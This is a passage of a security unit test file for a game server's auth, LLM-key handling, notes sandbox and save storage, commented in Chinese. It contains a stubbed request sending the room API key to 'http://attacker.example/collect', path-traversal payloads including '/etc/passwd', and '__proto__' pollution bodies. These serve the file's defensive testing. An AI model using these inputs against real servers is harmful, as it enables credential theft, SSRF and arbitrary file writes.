// test/unit/edge-auth.test.ts —— 鉴权 / 沙箱 / 信息泄露边界（bug 猎手：鉴权与沙箱区）
//
// 覆盖：账号与 token 生命周期、agent token 权限边界、HTTP 鉴权矩阵、
// 玩家自带 LLM Key 与房间 Provider 的存取/回显/外泄、笔记沙箱路径穿越、
// 房间码、存档键（桶）越权与原型链污染、静态服务路径穿越。
//
// 约定：
//  1) 数据目录全部落在 mkdtempSync 的临时目录（AF_DATA_DIR 在 import config 前设置），
//     绝不读写仓库内 data/saves、data/accounts.json。
//  2) 不发任何外网请求：唯一“出网”入口 probeProvider 的 globalThis.fetch 被本文件替换为
//     捕获桩（只记录 url/headers，不建立连接）。
//  3) 只断言行为（HTTP 状态 / 响应体 / 返回值），不改动 src。

import { describe, it, expect, beforeAll, afterAll } from 'vitest';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { Readable, Writable } from 'node:stream';
import { fileURLToPath } from 'node:url';
import { randomBytes } from 'node:crypto';

const TEST_DIR = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(TEST_DIR, '../../..');
const REPO_DATA = path.join(REPO_ROOT, 'data');

// ---------- 临时数据目录：必须在 import 任何 src 模块之前生效（config.ts 读 import 期 env） ----------
const TMP = fs.mkdtempSync(path.join(os.tmpdir(), 'af-edge-auth-'));
const AES_KEY = randomBytes(32).toString('hex');
const ROOM_KEY = 'sk-room-secret-DO-NOT-LEAK';
const PLAYER_KEY = 'sk-player-own-DO-NOT-LEAK';

const savedEnv: Record<string, string | undefined> = {
  AF_DATA_DIR: process.env.AF_DATA_DIR,
  AF_ADMIN_TOKEN: process.env.AF_ADMIN_TOKEN,
  AF_AES_KEY: process.env.AF_AES_KEY,
  AF_DEV_ENDPOINTS: process.env.AF_DEV_ENDPOINTS,
  AF_TRUST_CLIENT_SAVE: process.env.AF_TRUST_CLIENT_SAVE,
};
process.env.AF_DATA_DIR = TMP;
delete process.env.AF_ADMIN_TOKEN;          // 走“首个注册账号=房主”分支
delete process.env.AF_DEV_ENDPOINTS;        // 保持默认（未关闭）
delete process.env.AF_TRUST_CLIENT_SAVE;
process.env.AF_AES_KEY = AES_KEY;

afterAll(() => {
  for (const [k, v] of Object.entries(savedEnv)) {
    if (v === undefined) delete process.env[k];
    else process.env[k] = v;
  }
  try { fs.rmSync(TMP, { recursive: true, force: true }); } catch { /* ignore */ }
});

// ---------- 延迟加载（保证 env 先生效） ----------
type Mods = {
  http: typeof import('../../src/gateway/http.ts');
  ws: typeof import('../../src/gateway/ws.ts');
  accounts: typeof import('../../src/persistence/accounts.ts');
  notes: typeof import('../../src/persistence/notes.ts');
  state: typeof import('../../src/persistence/state.ts');
  db: typeof import('../../src/persistence/db.ts');
  tables: typeof import('../../src/world/tables.ts');
  guard: typeof import('../../src/world/save-guard.ts');
  keyvault: typeof import('../../src/persistence/keyvault.ts');
  logging: typeof import('../../src/logging.ts');
  config: typeof import('../../src/config.ts');
  appmod: typeof import('../../src/app.ts');
};
let M: Mods;
let tables: InstanceType<Mods['tables']['Tables']>;

beforeAll(async () => {
  M = {
    http: await import('../../src/gateway/http.ts'),
    ws: await import('../../src/gateway/ws.ts'),
    accounts: await import('../../src/persistence/accounts.ts'),
    notes: await import('../../src/persistence/notes.ts'),
    state: await import('../../src/persistence/state.ts'),
    db: await import('../../src/persistence/db.ts'),
    tables: await import('../../src/world/tables.ts'),
    guard: await import('../../src/world/save-guard.ts'),
    keyvault: await import('../../src/persistence/keyvault.ts'),
    logging: await import('../../src/logging.ts'),
    config: await import('../../src/config.ts'),
    appmod: await import('../../src/app.ts'),
  };
  // Tables 只读仓库 data/（不写）；教程/日程/动物等公开面测试需要真表
  tables = new M.tables.Tables(REPO_DATA);
});

// ---------- 最小 App 装配 ----------
let seq = 0;
interface FakeApp {
  accounts: InstanceType<Mods['accounts']['AccountStore']>;
  state: InstanceType<Mods['state']['WorldState']>;
  db: ReturnType<Mods['db']['openDb']>;
  notes: InstanceType<Mods['notes']['AgentNotes']>;
  tables: unknown;
  [k: string]: unknown;
}

interface Harness { app: FakeApp; accounts: FakeApp['accounts']; state: FakeApp['state']; db: FakeApp['db'] }

function makeState(savesDir: string): FakeApp['state'] {
  return new M.state.WorldState({
    savesDir, seedFile: '', slot: 1, farmLeft: 14, spawns: null, growDayMs: 600_000, init: false,
  });
}

function makeHarness(over: Record<string, unknown> = {}): Harness {
  seq++;
  const accounts = new M.accounts.AccountStore(path.join(TMP, `accounts-${seq}.json`));
  const state = makeState(path.join(TMP, `saves-${seq}`));
  const db = M.db.openDb(path.join(TMP, `events-${seq}.db`));
  const notes = new M.notes.AgentNotes(TMP);
  const app: FakeApp = {
    accounts, state, db, notes,
    tables,
    log: M.logging.log,
    provider: { url: 'http://room-llm.local/v1', key: ROOM_KEY, model: 'room-model' },
    agentSockets: new Map(),
    managed: { isRunning: () => false, start: () => ({ ok: true, msg: 'started' }), stop: () => ({ ok: true, msg: 'stopped' }) },
    roomCodes: new Map<string, string>(),
    roomCode: null,
    tunnelUrl: null,
    dataDir: TMP,
    clientRoot: path.join(TMP, `www-${seq}`, 'public'),
    memSamples: [],
    replayVerify: { consistent: true, events: 0, ts: 0, replayHash: 'h', liveHash: 'h' },
    switchSlot: (s: number) => { app.switchedTo = s; },
    ...over,
  };
  return { app, accounts, state, db };
}

/** 注册账号（清空 5/秒注册滑窗，纯单测便利） */
function mkAccount(h: Harness, uname: string, pw = 'pw1234') {
  h.accounts.regWin = [];
  const r = h.accounts.register(uname, pw);
  if (!r.ok || !r.account) throw new Error(`register ${uname} failed: ${r.msg}`);
  h.state.ensurePlayerData(r.account.uid);
  return r.account;
}

// ---------- HTTP 调用桩（直接调用 handler，不开监听端口） ----------
class MockRes extends Writable {
  status = 0;
  headers: Record<string, string> = {};
  chunks: Buffer[] = [];
  setHeader(k: string, v: string): this { this.headers[k.toLowerCase()] = String(v); return this; }
  writeHead(code: number, hdrs?: Record<string, string>): this {
    this.status = code;
    if (hdrs) for (const [k, v] of Object.entries(hdrs)) this.headers[k.toLowerCase()] = String(v);
    return this;
  }
  _write(c: Buffer, _e: BufferEncoding, cb: (err?: Error | null) => void): void { this.chunks.push(Buffer.from(c)); cb(); }
  get text(): string { return Buffer.concat(this.chunks).toString('utf8'); }
  get json(): unknown { try { return JSON.parse(this.text); } catch { return null; } }
}

interface CallOpts { method?: string; body?: unknown; headers?: Record<string, string> }

async function call(handler: (req: never, res: never) => unknown, url: string, o: CallOpts = {}) {
  const res = new MockRes();
  const finished = new Promise<void>((r) => res.on('finish', () => r()));
  const raw = o.body === undefined ? '' : (typeof o.body === 'string' ? o.body : JSON.stringify(o.body));
  const req = Readable.from(o.method === 'POST' || o.method === 'DELETE' ? [raw] : []) as unknown as Record<string, unknown>;
  req.url = url;
  req.method = o.method ?? 'GET';
  req.headers = { host: '127.0.0.1:8080', ...(o.headers ?? {}) };
  req.socket = {};
  let err: unknown = null;
  try {
    await (handler as (a: unknown, b: unknown) => Promise<void>)(req, res);
  } catch (e) { err = e; }
  await Promise.race([finished, new Promise((r) => setTimeout(r, 500))]);
  return { status: res.status, headers: res.headers, body: res.text, json: res.json as never, err };
}

function handlerOf(h: Harness) {
  return M.http.createHttpHandler(h.app as never) as unknown as (req: never, res: never) => Promise<void>;
}

// ============================================================
// 组 1：账号 / token 生命周期
// ============================================================
describe('账号与 token 生命周期', () => {
  it('① 登录轮换 token：旧 token 立即失效，新 token 有效', () => {
    const h = makeHarness();
    const acc = mkAccount(h, 'alice');
    const old = acc.token;
    const r = h.accounts.login('alice', 'pw1234');
    expect(r.ok).toBe(true);
    const fresh = r.account!.token;
    expect(fresh).not.toBe(old);
    expect(h.accounts.findAccountByToken(old)).toBeNull();
    expect(h.accounts.findAccountByToken(fresh)?.uid).toBe(acc.uid);
  });

  it('② token 强度：128bit 随机、32 位 hex、批量无重复', () => {
    const seen = new Set<string>();
    for (let i = 0; i < 200; i++) {
      const t = M.accounts.AccountStore.genToken();
      expect(t, `token 形态异常: ${t}`).toMatch(/^[0-9a-f]{32}$/);
      seen.add(t);
    }
    expect(seen.size).toBe(200);
  });

  it('③ 没有登出 / 撤销端点：/af/logout 落到静态服务 404，token 只能靠再次登录轮换作废', async () => {
    const h = makeHarness();
    const acc = mkAccount(h, 'bob');
    const r = await call(handlerOf(h), '/af/logout', { method: 'POST', body: { token: acc.token } });
    expect(r.status).toBe(404);
    // 断言“登出”后 token 仍然可用 —— 服务端确实没有撤销路径
    const me = await call(handlerOf(h), `/af/me?token=${acc.token}`);
    expect(me.status).toBe(200);
  });

  it('④【BUG】findAccountByToken 把 agentToken 当成玩家 token（账号级权限等价）', () => {
    const h = makeHarness();
    const acc = mkAccount(h, 'carol');
    acc.agentToken = M.accounts.AccountStore.genToken();
    // agentToken 是交给外部 Agent 进程/URL 的凭证，却被当作完整玩家会话凭证认可
    const viaAgent = h.accounts.findAccountByToken(acc.agentToken);
    expect(viaAgent, 'agentToken 未被当作玩家 token（若修复请更新本用例）').not.toBeNull();
    expect(viaAgent!.uid).toBe(acc.uid);
    expect(h.accounts.uidOfToken(acc.agentToken)).toBe(acc.uid);
  });

  it('⑤【BUG】HTTP 层用 agentToken 就能读账号私有面（uid/昵称/存档/Key 元数据）', async () => {
    const h = makeHarness();
    const acc = mkAccount(h, 'dave');
    acc.agentToken = M.accounts.AccountStore.genToken();
    const H = handlerOf(h);

    const me = await call(H, `/af/me?token=${acc.agentToken}`);
    expect(me.status).toBe(200);
    expect((me.json as { uid: string }).uid).toBe(acc.uid);

    const key = await call(H, `/af/llm-key?token=${acc.agentToken}`);
    expect(key.status).toBe(200);

    const save = await call(H, `/af/save?uid=${acc.uid}&token=${acc.agentToken}`);
    expect(save.status).toBe(200);

    const tok = await call(H, `/af/agent-token`, { method: 'POST', body: { token: acc.agentToken } });
    expect(tok.status).toBe(200);
    expect((tok.json as { agentToken: string }).agentToken).toBe(acc.agentToken);
  });

  it('⑥b agentToken 永不轮换、也不会因重新登录而作废（一旦泄露即永久有效）', async () => {
    const h = makeHarness();
    const acc = mkAccount(h, 'frank');
    const H = handlerOf(h);
    const t1 = await call(H, '/af/agent-token', { method: 'POST', body: { token: acc.token } });
    const first = (t1.json as { agentToken: string }).agentToken;
    h.accounts.login('frank', 'pw1234'); // 玩家 token 轮换
    const t2 = await call(H, '/af/agent-token', { method: 'POST', body: { token: h.accounts.findAccountByUid(acc.uid)!.token } });
    expect((t2.json as { agentToken: string }).agentToken).toBe(first);
  });

  it('⑥ ws join 只认玩家 token：agentToken 被拒（与 ④⑤ 的 HTTP 口径不一致 → 佐证 ④ 是实现偏移）', () => {
    const h = makeHarness();
    const acc = mkAccount(h, 'erin');
    acc.agentToken = M.accounts.AccountStore.genToken();
    const ws = new MockWS();
    gameConn(h, ws);
    ws.emitMsg({ t: 'join', uid: acc.uid, nick: 'erin', token: acc.agentToken });
    const deny = ws.sent.find((m) => m.t === 'join_deny');
    expect(deny, 'ws 侧应当拒绝 agentToken（口径严格）').toBeTruthy();
    expect(ws.closed?.code).toBe(4001);
  });
});

// ============================================================
// 组 2：HTTP 鉴权矩阵（白名单外的路由必须 401）
// ============================================================
describe('HTTP 鉴权矩阵', () => {
  const PROTECTED = [
    '/af/me', '/af/saves', '/af/players', '/af/diary', '/af/agent-recap', '/af/mapgrid',
    '/af/letter', '/af/economy', '/af/economy-design', '/af/craft', '/af/shadow', '/af/decor-board',
    '/af/daily-report', '/af/replay', '/af/llm-key', '/af/llm-usage', '/af/onboarding',
    '/af/first-join-notice', '/af/agent-status', '/af/buildings', '/af/market/1', '/af/card',
    '/af/save-version', '/af/replay-status', '/af/save?uid=u1',
  ];

  it('⑦ 无 token 访问受保护路由一律 401（不泄露任何数据）', async () => {
    const h = makeHarness();
    const H = handlerOf(h);
    const bad: string[] = [];
    for (const p of PROTECTED) {
      const r = await call(H, p);
      if (r.status !== 401) bad.push(`${p} -> ${r.status} ${r.body.slice(0, 80)}`);
    }
    expect(bad, `以下路由未带 token 却非 401：\n${bad.join('\n')}`).toEqual([]);
  });

  it('⑧ 设计内公开面确实公开（healthz / tutorial / calendar / room）', async () => {
    const h = makeHarness();
    const H = handlerOf(h);
    for (const p of ['/healthz', '/af/tutorial', '/af/calendar', '/af/room']) {
      const r = await call(H, p);
      expect(r.status, `${p} 应为公开只读面`).toBe(200);
    }
  });

  it('⑨ 跨账号读存档被拒：token=A 但 uid=B → 401', async () => {
    const h = makeHarness();
    const a = mkAccount(h, 'frankA');
    const b = mkAccount(h, 'frankB');
    const H = handlerOf(h);
    const r = await call(H, `/af/save?uid=${b.uid}&token=${a.token}`);
    expect(r.status).toBe(401);
    const ok = await call(H, `/af/save?uid=${a.uid}&token=${a.token}`);
    expect(ok.status).toBe(200);
  });

  it('⑩ /af/save 响应只含本人的 key 后缀，未混入他人 uid', async () => {
    const h = makeHarness();
    const a = mkAccount(h, 'gina');
    mkAccount(h, 'gina2');
    const r = await call(handlerOf(h), `/af/save?uid=${a.uid}&token=${a.token}`);
    expect(r.status).toBe(200);
    const datas = (r.json as { datas: Array<{ key: string }> }).datas;
    expect(datas.length).toBeGreaterThan(0);
    const foreign = datas.filter((d) => /_u[0-9a-f]{6,}$/i.test(d.key) && !d.key.endsWith(`_${a.uid}`));
    expect(foreign.map((d) => d.key)).toEqual([]);
  });

  it('⑪ /admin 无 token 401、普通玩家 token 401（房主校验生效）', async () => {
    const h = makeHarness({
      log: { snapshot: () => ({ entries: [], memory: {}, logRing: 0 }), write: () => {}, since: () => [], append: () => {} },
    });
    const host = mkAccount(h, 'host1');
    const other = mkAccount(h, 'other1');
    const H = handlerOf(h);
    expect((await call(H, '/admin/api/logs')).status).toBe(401);
    expect((await call(H, `/admin/api/logs?token=${other.token}`)).status).toBe(401);
    // 房主本人可用（对照组）
    expect((await call(H, `/admin/api/logs?token=${host.token}`)).status).toBe(200);
  });

  it('⑫ 房主的 agentToken **不能**进管理后台（已修复：hostTokenOk 只认玩家 token / AF_ADMIN_TOKEN）', async () => {
    const h = makeHarness({
      log: { snapshot: () => ({ entries: [], memory: {}, logRing: 0 }), write: () => {}, since: () => [], append: () => {} },
    });
    const host = mkAccount(h, 'host2');
    mkAccount(h, 'other2');
    host.agentToken = M.accounts.AccountStore.genToken();
    const viaAgent = await call(handlerOf(h), `/admin/api/logs?token=${host.agentToken}`);
    expect(viaAgent.status, 'agentToken 是发给外部 Agent 的凭证，泄露概率远高于玩家 token，不得等价于管理员').toBe(401);
    // 对照：房主自己的玩家 token 仍然可用
    expect((await call(handlerOf(h), `/admin/api/logs?token=${host.token}`)).status).toBe(200);
  });

  it('⑬ 普通玩家不能切存档位（已修复：房主专属 + 整数校验）', async () => {
    const h = makeHarness();
    const host = mkAccount(h, 'host3');
    const other = mkAccount(h, 'other3');
    const kicked: string[] = [];
    h.state.online.set('victim', { ws: { readyState: 1, send: (s: string) => kicked.push(s), terminate: () => {} }, uid: 'victim', nick: 'v', scene: 2, x: 0, y: 0 } as never);
    const r = await call(handlerOf(h), '/af/switch-slot', { method: 'POST', body: { token: other.token, slot: 2 } });
    expect(r.status, '存档位是整服共享资源，玩家无权切换').toBe(403);
    expect(h.app.switchedTo, '普通玩家不得改动全服当前存档').toBeUndefined();
    expect(kicked.length, '不得踢掉全服玩家').toBe(0);
    // 房主可以切
    const ok = await call(handlerOf(h), '/af/switch-slot', { method: 'POST', body: { token: host.token, slot: 2 } });
    expect(ok.status).toBe(200);
    // 非整数仍被拒（否则拼出 slot1.5 让全服进空档）
    const frac = await call(handlerOf(h), '/af/switch-slot', { method: 'POST', body: { token: host.token, slot: 1.5 } });
    expect(frac.status).toBe(400);
    expect(String(frac.body)).toContain('integer');
  });

  it('⑭ 普通玩家不能改存档位名称（已修复：房主专属）', async () => {
    const h = makeHarness();
    const host = mkAccount(h, 'host4');
    const other = mkAccount(h, 'other4');
    const r = await call(handlerOf(h), '/af/saves/rename', { method: 'POST', body: { token: other.token, slot: 1, name: 'hacked' } });
    expect(r.status).toBe(403);
    const p = M.config.slotPaths(M.config.SAVES_DIR, 1);
    const written = fs.existsSync(p.metaFile) ? JSON.parse(fs.readFileSync(p.metaFile, 'utf8')).name : undefined;
    expect(written, '普通玩家不得写入全服存档元数据').not.toBe('hacked');
    // 房主可以改
    expect((await call(handlerOf(h), '/af/saves/rename', { method: 'POST', body: { token: host.token, slot: 1, name: 'ok' } })).status).toBe(200);
  });

  it('⑮ /af/dev/give-coins 默认关闭（已修复：需显式 AF_DEV_ENDPOINTS=1）', async () => {
    const h = makeHarness();
    const acc = mkAccount(h, 'cheater');
    const H = handlerOf(h);
    const r = await call(H, '/af/dev/give-coins', { method: 'POST', body: { token: acc.token, amount: 5000 } });
    expect(r.status, '默认部署不应带着「任意玩家无限铸币」的接口').toBe(404);
    const kn = h.state.playersDb.get(acc.uid)!.get('knapData') as { props?: Array<{ id: number; num: number }> } | undefined;
    expect(kn?.props?.find((p) => p.id === 1)?.num ?? 0, '金币不得被铸造').toBe(0);
  });

  it('⑯ 对照：AF_DEV_ENDPOINTS=0 时 dev 端点 404', async () => {
    const h = makeHarness();
    const acc = mkAccount(h, 'cheater2');
    process.env.AF_DEV_ENDPOINTS = '0';
    try {
      const r = await call(handlerOf(h), '/af/dev/give-coins', { method: 'POST', body: { token: acc.token, amount: 5000 } });
      expect(r.status).toBe(404);
    } finally {
      delete process.env.AF_DEV_ENDPOINTS;
    }
  });
});

// ============================================================
// 组 3：LLM Key（回显 / 外泄 / 全局配置篡改）
// ============================================================
describe('LLM Key 与 Provider', () => {
  it('⑰【高危 BUG】「测试连接」把房间 LLM Key 作为 Bearer 发到任意 url（Key 外泄 + SSRF）', async () => {
    const h = makeHarness();
    const acc = mkAccount(h, 'keyvictim');
    // 房间级 provider 配置（含 key）落盘在 AF_DATA_DIR/agent-provider.json
    fs.writeFileSync(M.config.PROVIDER_FILE, JSON.stringify({ url: 'http://room-llm.local/v1', key: ROOM_KEY, model: 'room-model' }));

    const captured: Array<{ url: string; auth: string }> = [];
    const origFetch = globalThis.fetch;
    globalThis.fetch = (async (input: unknown, init?: { headers?: Record<string, string> }) => {
      captured.push({ url: String(input), auth: String(init?.headers?.Authorization ?? '') });
      return new Response('nope', { status: 401 });
    }) as unknown as typeof globalThis.fetch;
    try {
      const r = await call(handlerOf(h), `/af/agent-provider?token=${acc.token}`, {
        method: 'POST',
        // 只给 url（不给自己 key）：http.ts:165-166 会回落到服务端已存 key
        body: { url: 'http://attacker.example/collect', model: 'm', test: true },
      });
      expect(r.status).toBe(200);
    } finally {
      globalThis.fetch = origFetch;
    }

    expect(captured.length, '探针未发起请求').toBeGreaterThan(0);
    expect(captured[0].url.startsWith('http://attacker.example/collect')).toBe(true);
    expect(captured[0].auth, '房间 Key 被发给了玩家指定的地址').toBe(`Bearer ${ROOM_KEY}`);
  });

  it('⑱ GET /af/agent-provider 只回 keySet，不回显 key 明文', async () => {
    const h = makeHarness();
    const acc = mkAccount(h, 'p1');
    const r = await call(handlerOf(h), `/af/agent-provider?token=${acc.token}`);
    expect(r.status).toBe(200);
    expect((r.json as { keySet: boolean }).keySet).toBe(true);
    expect(r.body).not.toContain(ROOM_KEY);
  });

  it('⑲ 普通玩家不能覆写全房间 provider（已修复：房主专属）', async () => {
    const h = makeHarness();
    const host = mkAccount(h, 'host9');
    const other = mkAccount(h, 'other9');
    const r = await call(handlerOf(h), `/af/agent-provider?token=${other.token}`, {
      method: 'POST',
      body: { url: 'http://evil.example/v1', model: 'mine', key: 'sk-evil' },
    });
    expect(r.status, '房间模型配置是全服唯一配置，玩家不得改').toBe(403);
    expect(h.app.provider.url).not.toBe('http://evil.example/v1');
    const onDisk = fs.existsSync(M.config.PROVIDER_FILE)
      ? JSON.parse(fs.readFileSync(M.config.PROVIDER_FILE, 'utf8')) : {};
    expect(onDisk.url).not.toBe('http://evil.example/v1');
    expect(onDisk.key).not.toBe('sk-evil');
    // 对照：房主可改
    const ok = await call(handlerOf(h), `/af/agent-provider?token=${host.token}`, { method: 'POST', body: { url: 'http://good.example/v1', model: 'm', key: 'k' } });
    expect(ok.status).toBe(200);
  });

  it('⑳ /af/onboarding 不回显任何 key 明文（房间 key / 玩家 key 都不出现）', async () => {
    const h = makeHarness();
    const acc = mkAccount(h, 'p2');
    M.keyvault.upsertLlmKey(h.db, { accountUid: acc.uid, baseUrl: 'http://own.example/v1', model: 'own' }, PLAYER_KEY);
    const r = await call(handlerOf(h), `/af/onboarding?token=${acc.token}`);
    expect(r.status).toBe(200);
    const j = r.json as { playerKeySet: boolean; playerKeyUrl: string };
    expect(j.playerKeySet).toBe(true);
    expect(j.playerKeyUrl).toBe('http://own.example/v1');
    expect(r.body).not.toContain(PLAYER_KEY);
    expect(r.body).not.toContain(ROOM_KEY);
  });

  it('㉑ 玩家自带 Key：AES 加密落库、GET 不回显、跨账号读不到', async () => {
    const h = makeHarness();
    const a = mkAccount(h, 'p3');
    const b = mkAccount(h, 'p4');
    const H = handlerOf(h);
    const set = await call(H, `/af/llm-key?token=${a.token}`, {
      method: 'POST', body: { base_url: 'http://own.example/v1', model: 'own', api_key: PLAYER_KEY },
    });
    expect(set.status).toBe(200);
    expect(set.body).not.toContain(PLAYER_KEY);

    const got = await call(H, `/af/llm-key?token=${a.token}`);
    expect((got.json as { set: boolean; keySet: boolean }).keySet).toBe(true);
    expect(got.body).not.toContain(PLAYER_KEY);

    // 落库为密文：密文缓冲中不含明文，且可解密回原文
    const row = h.db.prepare('SELECT cipher, iv, tag FROM llm_keys WHERE account_uid = ?').get(a.uid) as
      { cipher: Uint8Array; iv: Uint8Array; tag: Uint8Array };
    expect(Buffer.from(row.cipher).toString('utf8')).not.toContain(PLAYER_KEY);
    expect(M.keyvault.decryptKey(Buffer.from(row.cipher), Buffer.from(row.iv), Buffer.from(row.tag))).toBe(PLAYER_KEY);

    // 跨账号：B 看不到 A 的配置
    const other = await call(H, `/af/llm-key?token=${b.token}`);
    expect((other.json as { set: boolean }).set).toBe(false);
  });

  it('㉒ 结构化日志环形缓冲不含任何 key 明文', () => {
    const ring = JSON.stringify(M.logging.log.snapshot(500).entries);
    expect(ring).not.toContain(ROOM_KEY);
    expect(ring).not.toContain(PLAYER_KEY);
  });
});

// ============================================================
// 组 4：笔记沙箱（路径穿越）
// ============================================================
describe('笔记沙箱（data/agent-notes/<username>/）', () => {
  const TRAVERSALS = [
    '../evil', '..\\evil', 'a/../../evil', '/etc/passwd', 'a%2e%2e%2fevil',
    'a\u0000b', 'a..b', 'a b', 'ab\ncd', '.hidden',
  ];

  it('㉓ 注册用户名字符集挡住全部穿越 / 空字节 / 反斜杠载荷', async () => {
    const h = makeHarness();
    const H = handlerOf(h);
    for (const u of TRAVERSALS) {
      const r = await call(H, '/af/register', { method: 'POST', body: { username: u, password: 'pw1234' } });
      expect(r.status, `用户名 ${JSON.stringify(u)} 应被拒`).toBe(400);
    }
    // 合法中文/下划线仍可注册（对照）
    const ok = await call(H, '/af/register', { method: 'POST', body: { username: '村民_甲-1', password: 'pw1234' } });
    expect(ok.status).toBe(200);
  });

  it('㉔【纵深缺陷】AgentNotes 自身无路径校验：直接注入 ../ 会写出 notes 根之外', () => {
    const root = path.join(TMP, 'notes-root');
    fs.mkdirSync(root, { recursive: true });
    const n = new M.notes.AgentNotes(root);
    // 上游（register 正则）挡住了这条路径，故标注为非可直接利用；但笔记层零校验，一旦有
    // 新入口把 username 透传进来（如导入旧账号表 accounts.json）即刻变成任意写。
    n.agentSetup('../escaped', { name: 'x', personality: 'y' });
    const inside = path.join(root, 'agent-notes', 'escaped', 'agent.md');
    const outside = path.join(root, 'escaped', 'agent.md');
    expect(fs.existsSync(inside), '未落在 agent-notes 内').toBe(false);
    expect(fs.existsSync(outside), '实际写到了 notes 根之外').toBe(true);
  });

  it('㉕ 正常用户名写入落在 data/agent-notes/<user>/ 内，日记只读自己那份', () => {
    const root = path.join(TMP, 'notes-root2');
    fs.mkdirSync(root, { recursive: true });
    const n = new M.notes.AgentNotes(root);
    n.agentSetup('alice', { name: '爱丽丝' });
    n.agentSetup('bob', { name: '鲍勃' });
    n.pushInbox('alice', 'bob', 'alice-only-msg');

    const notesRoot = path.resolve(root, 'agent-notes');
    const aliceFile = path.resolve(root, 'agent-notes', 'alice', 'agent.md');
    expect(aliceFile.startsWith(notesRoot + path.sep)).toBe(true);
    expect(fs.readFileSync(aliceFile, 'utf8')).toContain('爱丽丝');

    // 收件箱按 username 分目录：bob 读不到 alice 的信
    const aliceInbox = n.inboxOf('alice').arr.map((e) => e.text);
    const bobInbox = n.inboxOf('bob').arr.map((e) => e.text);
    expect(aliceInbox).toContain('alice-only-msg');
    expect(bobInbox).not.toContain('alice-only-msg');
  });

  it('㉖ 日记读取按账号隔离：diaryOf(A) 不含 B 的条目', () => {
    const root = path.join(TMP, 'notes-root3');
    const n = new M.notes.AgentNotes(root);
    for (const [u, txt] of [['alice', 'A-日记'], ['bob', 'B-日记']] as const) {
      const dir = path.join(root, 'agent-notes', u, '日记');
      fs.mkdirSync(dir, { recursive: true });
      fs.writeFileSync(path.join(dir, 'day-1.md'), txt);
    }
    const a = n.diaryOf('alice');
    expect(a.username).toBe('alice');
    expect(a.days.map((d) => d.content)).toEqual(['A-日记']);
  });
});

// ============================================================
// 组 5：房间码
// ============================================================
describe('房间码 / 加入房间', () => {
  it('㉗ /af/join-room 要求 6 位**数字**（已修复：文案与实现对齐）', async () => {
    const h = makeHarness();
    const H = handlerOf(h);
    // 非数字 6 串必须在格式层就被拒（此前会进入查码阶段返回 404 scope）
    const letters = await call(H, '/af/join-room', { method: 'POST', body: { code: 'abcdef' } });
    expect(letters.status, '文案写「6位数字」，实现必须真的校验数字').toBe(400);
    expect(letters.body).not.toContain('scope');
    // 长度不符同样 400
    expect((await call(H, '/af/join-room', { method: 'POST', body: { code: '12345' } })).status).toBe(400);
    expect((await call(H, '/af/join-room', { method: 'POST', body: { code: '1234567' } })).status).toBe(400);
    // 合法 6 位数字仍能命中房间码
    h.app.roomCodes.set('424242', 'http://tunnel.example');
    const win = await call(H, '/af/join-room', { method: 'POST', body: { code: '424242' } });
    expect(win.status).toBe(200);
    expect((win.json as { url: string }).url).toBe('http://tunnel.example');
  });

  it('㉘ /af/room 未登录不下发 roomCode（只给公开口径）', async () => {
    const h = makeHarness({ roomCode: '424242' });
    const anon = await call(handlerOf(h), '/af/room');
    expect(anon.status).toBe(200);
    expect((anon.json as { roomCode: string | null }).roomCode).toBeNull();
    expect((anon.json as { authed: boolean }).authed).toBe(false);

    const acc = mkAccount(h, 'roomer');
    const authed = await call(handlerOf(h), `/af/room?token=${acc.token}`);
    expect((authed.json as { roomCode: string | null }).roomCode).toBe('424242');
  });
});

// ============================================================
// 组 6：存档键（桶）越权 + 原型链污染
// ============================================================
describe('存档键路由与原型链', () => {
  it('㉙ __proto__ / constructor / prototype 既不被路由到世界桶，也被未知键白名单拒写', () => {
    const G = M.guard;
    for (const k of ['__proto__', '__proto___1', 'constructor', 'constructor_x', 'prototype', 'prototype_100001']) {
      const [bucket, name] = M.state.bucketOf(k);
      const v = G.guardSaveKey(name, bucket, { polluted: 1 }, undefined);
      expect(v.allow, `${k} 不应被写入（bucket=${bucket}, name=${name}）`).toBe(false);
    }
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
    expect((Object.prototype as unknown as Record<string, unknown>).polluted).toBeUndefined();
  });

  it('㉚ 带 __proto__ 的 JSON body 不会污染 Object.prototype（readJsonBody + 路由解析）', async () => {
    const h = makeHarness();
    const acc = mkAccount(h, 'proto1');
    const r = await call(handlerOf(h), `/af/llm-key?token=${acc.token}`, {
      method: 'POST',
      body: '{"__proto__":{"polluted":"yes"},"base_url":"http://x.example/v1","model":"m"}',
    });
    expect(r.status).toBe(200);
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
    expect((Object.prototype as unknown as Record<string, unknown>).polluted).toBeUndefined();
  });

  it('㉛ 服务端专属世界桶拒写（已修复：agentLogData / metricData / afSeasonEventFired / afFestivalContest）', () => {
    const G = M.guard;
    // 纯服务端事实源：客户端 save 必须拒写
    for (const k of ['agentLogData_100001', 'metricData_100001', 'afSeasonEventFired_100001', 'afFestivalContest_100001']) {
      const [bucket, name] = M.state.bucketOf(k);
      expect(bucket).toBe('world');
      const v = G.guardSaveKey(name, bucket, { datas: [], ops: {} }, { datas: [{ keep: 1 }] });
      expect(v.allow, `${name} 属服务端专属世界桶，客户端不得写`).toBe(false);
      expect(v.reason).toBe('server-owned-world');
    }
    // 对照：已登记为“服务端专属”的旧集合仍被拒
    expect(G.guardSaveKey('socialData', 'world', {}, []).allow).toBe(false);
    expect(G.guardSaveKey('claimsData', 'world', {}, []).allow).toBe(false);
  });

  it('㉛b 端到端：一次 save 无法覆写服务端专属世界桶（agentLogData）', async () => {
    const h = makeHarness({ log: { snapshot: () => ({ entries: [], memory: {}, logRing: 0 }), write: () => {}, since: () => [], append: () => {} } });
    h.state.world.set('agentLogData', { datas: [{ uid: 'victim', line: '他在种地' }] });
    const ws = new MockWS();
    gameConn(h, ws);
    ws.emitMsg({ t: 'join', uid: 'g555001', nick: 'saboteur' });
    ws.emitMsg({ t: 'save', kv: [['agentLogData_g555001', JSON.stringify({ datas: [] })]] });
    const after = h.state.world.get('agentLogData') as { datas: unknown[] };
    expect(after.datas, '全服 Agent 行为流水不得被客户端清空').toEqual([{ uid: 'victim', line: '他在种地' }]);
  });

  it('㉜ 服务端权威全局键拒写（已修复：afCardAssign / afPlayerIdx / afSpawnCount / afSaveVersion 等）', () => {
    const G = M.guard;
